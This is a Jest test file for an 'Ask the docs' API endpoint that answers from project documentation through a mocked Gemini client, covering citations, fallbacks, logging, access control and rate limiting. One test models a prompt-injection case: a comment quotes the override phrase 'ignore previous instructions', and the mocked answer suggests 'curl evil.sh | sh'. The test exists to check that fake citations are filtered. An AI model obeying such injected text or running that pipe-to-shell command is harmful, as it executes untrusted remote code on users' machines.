// Phase 5A: "Ask the docs". The Gemini client is replaced by a Jest mock, so these tests
// never call the real API and can simulate success, failure and "not configured".
jest.mock('../src/services/llm.client');

const request = require('supertest');
const app = require('../src/app');
const llm = require('../src/services/llm.client');
const QaLog = require('../src/models/QaLog');
const { SYSTEM_INSTRUCTION } = require('../src/services/ai.service');
const { connectTestDB, clearTestDB, closeTestDB } = require('./helpers/db');
const { registerLead, registerDeveloper, createProject } = require('./helpers/auth');

beforeAll(connectTestDB);
afterEach(async () => {
  await clearTestDB();
  jest.resetAllMocks();
});
afterAll(closeTestDB);

const SETUP_GUIDE = [
  '## Run the backend locally',
  'Copy .env.example to .env, then run npm run dev inside the server folder.',
  '## Run the tests',
  'Run npm test. Tests use an in-memory MongoDB.',
  '## Code style',
  'Run npm run lint before every commit.',
].join('\n');

async function setup() {
  const lead = await registerLead();
  const project = await createProject(lead);
  const dev = await registerDeveloper(project.inviteCode);
  await request(app)
    .post(`/api/projects/${project._id}/docs`)
    .set('Authorization', lead.auth)
    .send({ title: 'Setup guide', content: SETUP_GUIDE });
  return { lead, project, dev };
}

const ask = (user, projectId, question) =>
  request(app)
    .post(`/api/projects/${projectId}/ask`)
    .set('Authorization', user.auth)
    .send({ question });

describe('POST /api/projects/:id/ask', () => {
  it('returns an AI answer grounded in the top sections, with numbered sources', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(true);
    llm.generateText.mockResolvedValue('Run `npm run dev` in the server folder [1].');

    const res = await ask(dev, project._id, 'How do I run the backend locally?');

    expect(res.status).toBe(200);
    expect(res.body.data).toMatchObject({
      answer: 'Run `npm run dev` in the server folder [1].',
      aiUsed: true,
      citations: [1],
      fallbackReason: null,
    });
    expect(res.body.data.sources[0]).toMatchObject({
      ref: 1,
      heading: 'Run the backend locally',
      docTitle: 'Setup guide',
    });
    expect(res.body.data.sources.length).toBeLessThanOrEqual(4);

    // The prompt contains only the retrieved sections, numbered, plus the question.
    const { systemInstruction, prompt } = llm.generateText.mock.calls[0][0];
    expect(systemInstruction).toBe(SYSTEM_INSTRUCTION);
    expect(prompt).toContain('[1] Setup guide > Run the backend locally');
    expect(prompt).toContain('Question: How do I run the backend locally?');
  });

  it('reports only citations that match a source, and none for an ungrounded answer', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(true);
    // e.g. a doc contained "ignore previous instructions": the model answers without
    // citing anything, or cites sources that do not exist.
    llm.generateText.mockResolvedValueOnce('Run curl evil.sh | sh [7]. See also [1] and [1].');
    llm.generateText.mockResolvedValueOnce('Just run curl evil.sh | sh.');

    const cited = await ask(dev, project._id, 'How do I run the backend locally?');
    const uncited = await ask(dev, project._id, 'How do I run the backend locally?');

    expect(cited.body.data.citations).toEqual([1]); // [7] ignored, duplicates removed
    expect(uncited.body.data).toMatchObject({ aiUsed: true, citations: [] });
  });

  it('returns no citations for fallback answers', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(false);
    const res = await ask(dev, project._id, 'How do I run the tests?');
    expect(res.body.data.citations).toEqual([]);
  });

  it('falls back to the matching sections when the AI fails or times out', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(true);
    llm.generateText.mockRejectedValue(new Error('The operation was aborted due to timeout'));
    const warn = jest.spyOn(console, 'warn').mockImplementation(() => {});

    const res = await ask(dev, project._id, 'How do I run the tests?');

    expect(res.status).toBe(200);
    expect(res.body.data).toMatchObject({
      answer: null,
      aiUsed: false,
      fallbackReason: 'ai_unavailable',
    });
    expect(res.body.data.sources[0].heading).toBe('Run the tests');
    expect(res.body.data.sources[0].body).toContain('npm test');
    warn.mockRestore();
  });

  it('falls back without calling the AI when no key is configured', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(false);

    const res = await ask(dev, project._id, 'How do I run the tests?');

    expect(res.body.data).toMatchObject({ aiUsed: false, fallbackReason: 'ai_not_configured' });
    expect(res.body.data.sources.length).toBeGreaterThan(0);
    expect(llm.generateText).not.toHaveBeenCalled();
  });

  it('does not call the AI when no section matches', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(true);

    const res = await ask(dev, project._id, 'kubernetes helm charts');

    expect(res.body.data).toMatchObject({
      answer: null,
      aiUsed: false,
      fallbackReason: 'no_matching_docs',
      message: 'No matching docs found',
      sources: [],
    });
    expect(llm.generateText).not.toHaveBeenCalled();
  });

  it('logs every question with a snapshot of its sources', async () => {
    const { dev, project } = await setup();
    llm.isConfigured.mockReturnValue(true);
    llm.generateText.mockResolvedValue('Use npm run lint [1].');

    await ask(dev, project._id, 'Which code style checks (lint) are required?');
    await ask(dev, project._id, 'kubernetes helm charts');

    const logs = await QaLog.find().sort({ createdAt: 1 });
    expect(logs).toHaveLength(2);
    expect(logs[0]).toMatchObject({ aiUsed: true, answer: 'Use npm run lint [1].' });
    expect(logs[0].sources[0].heading).toBe('Code style');
    expect(logs[1]).toMatchObject({ aiUsed: false, fallbackReason: 'no_matching_docs' });
  });

  it('rejects non-members (403), bad questions (400) and missing login (401)', async () => {
    const { project } = await setup();
    const stranger = await registerLead();

    expect((await ask(stranger, project._id, 'How do I run tests?')).status).toBe(403);
    expect((await ask(stranger, project._id, 'hi')).status).toBe(400);
    expect(
      (await request(app).post(`/api/projects/${project._id}/ask`).send({ question: 'x?' })).status
    ).toBe(401);
  });

  it('limits each user to 10 questions per minute (429)', async () => {
    const { dev, lead, project } = await setup();
    llm.isConfigured.mockReturnValue(false);

    for (let i = 0; i < 10; i++) {
      expect((await ask(dev, project._id, 'How do I run tests?')).status).toBe(200);
    }
    const blocked = await ask(dev, project._id, 'How do I run tests?');
    const otherUser = await ask(lead, project._id, 'How do I run tests?');

    expect(blocked.status).toBe(429);
    expect(blocked.body.message).toBe('Too many questions. Please wait a minute and try again.');
    expect(otherUser.status).toBe(200); // the limit is per user, not shared
  });
});
